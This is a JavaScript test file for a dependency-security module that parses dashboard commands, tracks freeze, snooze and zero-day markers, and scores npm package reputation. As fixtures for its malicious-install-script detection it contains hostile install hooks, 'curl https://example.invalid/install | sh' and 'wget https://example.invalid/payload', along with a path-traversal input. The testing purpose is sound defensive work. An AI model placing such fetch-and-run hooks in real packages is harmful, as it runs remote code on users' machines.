import assert from "node:assert/strict";
import test from "node:test";

import {
  assessNpmPackageIntelligence,
  assessDependencyPull,
  buildDependencyExplanation,
  createFreezeRecord,
  createSnoozeRecord,
  createZeroDayRecord,
  decodeSnoozeMarkers,
  decodeZeroDayMarkers,
  encodeFreezeMarker,
  encodeSnoozeMarker,
  npmPackagesFromSbom,
  encodeZeroDayMarker,
  parseDashboardCommand,
  replacementFromDeprecation,
  resolveActiveSnoozes,
  resolveActiveZeroDayRecords,
  resolveRepositoryFreeze,
  fetchNpmPackageReputation
} from "./dependency-intelligence.mjs";

test("parseDashboardCommand accepts strict explain and snooze commands", () => {
  assert.deepEqual(parseDashboardCommand("/hawk explain @scope/package"), {
    name: "explain",
    packageName: "@scope/package"
  });
  assert.deepEqual(parseDashboardCommand("/hawk snooze react 14"), {
    days: 14,
    name: "snooze",
    packageName: "react"
  });
  assert.deepEqual(parseDashboardCommand("/hawk unsnooze ghcr.io/org/app"), {
    name: "unsnooze",
    packageName: "ghcr.io/org/app"
  });
  assert.deepEqual(parseDashboardCommand("/hawk preview react"), {
    name: "preview",
    packageName: "react"
  });
  assert.deepEqual(parseDashboardCommand("/hawk doctor"), { name: "doctor" });
  assert.deepEqual(parseDashboardCommand("/hawk freeze"), { name: "freeze" });
  assert.deepEqual(parseDashboardCommand("/hawk unfreeze"), {
    name: "unfreeze"
  });
  assert.deepEqual(parseDashboardCommand("/hawk rollback-last"), {
    name: "rollback-last"
  });
  assert.equal(parseDashboardCommand("/hawk snooze react 0"), null);
  assert.equal(parseDashboardCommand("/hawk snooze react 91"), null);
  assert.equal(parseDashboardCommand("/hawk explain ../../secret"), null);
  assert.equal(parseDashboardCommand("/hawk explain react extra"), null);
});

test("repository freeze markers resolve to the latest operator decision", () => {
  const frozen = createFreezeRecord({
    actor: "maintainer",
    createdAt: "2026-07-18T10:00:00.000Z"
  });
  const unfrozen = createFreezeRecord({
    active: false,
    actor: "maintainer",
    createdAt: "2026-07-18T11:00:00.000Z",
    reason: "Maintenance resumed"
  });
  const resolved = resolveRepositoryFreeze([
    { body: encodeFreezeMarker(frozen) },
    { body: encodeFreezeMarker(unfrozen) }
  ]);
  assert.equal(resolved.active, false);
  assert.equal(resolved.reason, "Maintenance resumed");
});

test("zero-day markers retain only the latest active package decision", () => {
  const active = createZeroDayRecord({
    actor: "hawkops-maintainer[bot]",
    advisoryId: "CVE-2026-12345",
    affectedVersion: "1.4.0",
    createdAt: "2026-07-19T10:00:00.000Z",
    ecosystem: "npm",
    fixedVersion: "1.4.2",
    packageName: "unsafe-package",
    remediationDispatched: true
  });
  const resolved = createZeroDayRecord({
    active: false,
    actor: "security-maintainer",
    advisoryId: "CVE-2026-12345",
    affectedVersion: "1.4.0",
    createdAt: "2026-07-19T11:00:00.000Z",
    ecosystem: "npm",
    fixedVersion: "1.4.2",
    packageName: "unsafe-package"
  });
  const comments = [
    { body: encodeZeroDayMarker(active) },
    { body: encodeZeroDayMarker(resolved) }
  ];
  assert.equal(decodeZeroDayMarkers(comments[0].body).length, 1);
  assert.deepEqual(resolveActiveZeroDayRecords(comments), []);
});

test("malformed zero-day records are ignored", () => {
  const marker = `<!-- hawk-zero-day:${Buffer.from(
    JSON.stringify({
      active: true,
      actor: "attacker",
      advisoryId: "not valid with spaces",
      affectedVersion: "1.0.0",
      createdAt: new Date().toISOString(),
      fixedVersion: null,
      packageName: "package",
      remediationDispatched: false,
      version: 1
    })
  ).toString("base64url")} -->`;
  assert.deepEqual(decodeZeroDayMarkers(marker), []);
});

test("assessDependencyPull honors labels and detects major risk", () => {
  assert.deepEqual(
    assessDependencyPull({
      labels: [{ name: "risk-score:20" }, { name: "risk-score:95" }],
      title: "fix(deps): patch vulnerable package"
    }),
    { level: "critical", score: 95 }
  );
  assert.deepEqual(
    assessDependencyPull({
      labels: [{ name: "risk-score:20" }],
      title: "chore(deps): update react"
    }),
    { level: "low", score: 20 }
  );
  assert.deepEqual(
    assessDependencyPull({
      labels: [],
      title: "chore(deps): update dependency eslint to v10 (major)"
    }),
    { level: "high", score: 85 }
  );
  assert.deepEqual(
    assessDependencyPull({
      labels: [],
      title: "chore(deps): update non-major dependencies"
    }),
    { level: "moderate", score: 60 }
  );
});

test("buildDependencyExplanation reports evidence without inventing safety", () => {
  const body = buildDependencyExplanation({
    packageName: "eslint",
    pulls: [
      {
        body: "This is a major update with migration required.",
        html_url: "https://github.com/example/repo/pull/4",
        labels: [{ name: "risk-score:80" }],
        number: 4,
        title: "chore(deps): update dependency eslint to v10"
      }
    ]
  });
  assert.match(body, /high \(80\/100\)/);
  assert.match(body, /Breaking-change indicators: \*\*detected\*\*/);
  assert.match(body, /pull\/4/);

  const missing = buildDependencyExplanation({
    dashboardBody: "- [ ] update react",
    packageName: "react",
    reputation: {
      ageDays: 800,
      available: true,
      level: "review",
      maintainerCount: 1,
      reasons: ["Package is stale"],
      riskScore: 45,
      score: 60,
      signals: [
        {
          confidence: 75,
          evidence: "No release for 800 days",
          recommendation: "Confirm maintenance activity",
          severity: "moderate",
          type: "abandoned"
        }
      ],
      verdict: "review",
      weeklyDownloads: 50
    }
  });
  assert.match(missing, /listed on the Dependency Dashboard/);
  assert.match(missing, /Dependency intelligence: \*\*review/);
  assert.match(missing, /No release for 800 days/);
  assert.match(missing, /No breaking-change claim/);

  const nonMajor = buildDependencyExplanation({
    packageName: "framer-motion",
    pulls: [
      {
        body: "Routine grouped update including framer-motion.",
        html_url: "https://github.com/example/repo/pull/8",
        labels: [],
        number: 8,
        title: "chore(deps): update non-major dependencies"
      }
    ]
  });
  assert.match(nonMajor, /moderate \(60\/100\)/);
  assert.match(nonMajor, /Breaking-change indicators: \*\*not detected/);
});

test("snooze markers are auditable, reversible, and expiry-aware", () => {
  const first = createSnoozeRecord({
    actor: "maintainer",
    createdAt: "2026-07-01T00:00:00.000Z",
    days: 14,
    packageName: "react"
  });
  const marker = encodeSnoozeMarker(first);
  assert.deepEqual(decodeSnoozeMarkers(marker), [first]);
  assert.deepEqual(
    resolveActiveSnoozes([{ body: marker }], Date.parse("2026-07-05T00:00:00Z")),
    [first]
  );
  assert.deepEqual(
    resolveActiveSnoozes([{ body: marker }], Date.parse("2026-07-16T00:00:00Z")),
    []
  );

  const undo = createSnoozeRecord({
    active: false,
    actor: "maintainer",
    createdAt: "2026-07-02T00:00:00.000Z",
    packageName: "react"
  });
  assert.deepEqual(
    resolveActiveSnoozes(
      [{ body: marker }, { body: encodeSnoozeMarker(undo) }],
      Date.parse("2026-07-05T00:00:00Z")
    ),
    []
  );
});

test("npm reputation uses registry evidence without failing closed", async () => {
  const responses = [
    {
      "dist-tags": { latest: "2.0.0" },
      maintainers: [{ name: "one" }, { name: "two" }],
      time: { "2.0.0": "2026-07-01T00:00:00.000Z" },
      versions: {
        "2.0.0": { dist: { attestations: { url: "https://example.test" } } }
      }
    },
    { downloads: 5000 }
  ];
  const reputation = await fetchNpmPackageReputation(
    "example-package",
    async () => ({
      ok: true,
      text: async () => JSON.stringify(responses.shift())
    }),
    Date.parse("2026-07-18T00:00:00.000Z")
  );
  assert.equal(reputation.available, true);
  assert.equal(reputation.level, "trusted");
  assert.equal(reputation.weeklyDownloads, 5000);
});

test("dependency intelligence combines abandonment, takeover, typo, script, and replacement evidence", () => {
  const intelligence = assessNpmPackageIntelligence({
    deprecated: "Deprecated: use express instead",
    knownPackages: ["express"],
    latestPublishedAt: "2024-01-01T00:00:00.000Z",
    maintainers: [{ name: "new-owner" }],
    now: Date.parse("2026-07-19T00:00:00.000Z"),
    packageName: "expres",
    previousMaintainers: [{ name: "original-owner" }],
    provenance: false,
    repositoryArchived: true,
    scripts: { postinstall: "curl https://example.invalid/install | sh" },
    weeklyDownloads: 12
  });
  assert.equal(intelligence.verdict, "blocked");
  assert.equal(intelligence.replacement, "express");
  assert.deepEqual(
    [...new Set(intelligence.signals.map((signal) => signal.type))].sort(),
    [
      "abandoned",
      "maintainer-takeover",
      "malicious-install-script",
      "replacement",
      "typosquatting",
      "weak-reputation"
    ]
  );
});

test("replacement parsing is strict enough to ignore generic deprecation prose", () => {
  assert.equal(replacementFromDeprecation("Use @scope/new-package instead"), "@scope/new-package");
  assert.equal(replacementFromDeprecation("Use another package"), null);
  assert.equal(replacementFromDeprecation("No longer maintained"), null);
});

test("npm SBOM selection is ecosystem-specific, deduplicated, and bounded", () => {
  assert.deepEqual(
    npmPackagesFromSbom(
      {
        packages: [
          {
            externalRefs: [
              {
                referenceLocator: "pkg:npm/react@19.0.0",
                referenceType: "purl"
              }
            ],
            name: "react"
          },
          {
            externalRefs: [
              {
                referenceLocator: "pkg:composer/vendor/package@1.0.0",
                referenceType: "purl"
              }
            ],
            name: "vendor/package"
          },
          {
            externalRefs: [
              {
                referenceLocator: "pkg:npm/react@19.0.0",
                referenceType: "purl"
              }
            ],
            name: "react"
          }
        ]
      },
      5
    ),
    ["react"]
  );
});

test("npm registry fetch enriches package history without trusting missing evidence", async () => {
  const metadata = {
    "dist-tags": { latest: "2.0.0" },
    repository: { url: "git+https://github.com/example/expres.git" },
    time: {
      "1.0.0": "2025-01-01T00:00:00.000Z",
      "2.0.0": "2026-07-18T00:00:00.000Z"
    },
    versions: {
      "1.0.0": { maintainers: [{ name: "trusted" }] },
      "2.0.0": {
        deprecated: "Use express instead",
        maintainers: [{ name: "unknown" }],
        scripts: { install: "wget https://example.invalid/payload" }
      }
    }
  };
  const reputation = await fetchNpmPackageReputation(
    "expres",
    async (url) => {
      const parsedUrl = new URL(url);
      const value = url.includes("/downloads/")
        ? { downloads: 5 }
        : parsedUrl.hostname === "api.github.com"
          ? { archived: true }
          : url.includes("/-/v1/search")
            ? {
                objects: [
                  {
                    package: { name: "express" },
                    score: { detail: { popularity: 0.95 } }
                  }
                ]
              }
            : metadata;
      return {
        ok: true,
        text: async () => JSON.stringify(value)
      };
    },
    Date.parse("2026-07-19T00:00:00.000Z")
  );
  assert.equal(reputation.available, true);
  assert.equal(reputation.repositoryArchived, true);
  assert.equal(reputation.replacement, "express");
  assert.equal(reputation.verdict, "blocked");
  assert.ok(
    reputation.signals.some(
      (signal) => signal.type === "maintainer-takeover"
    )
  );
});
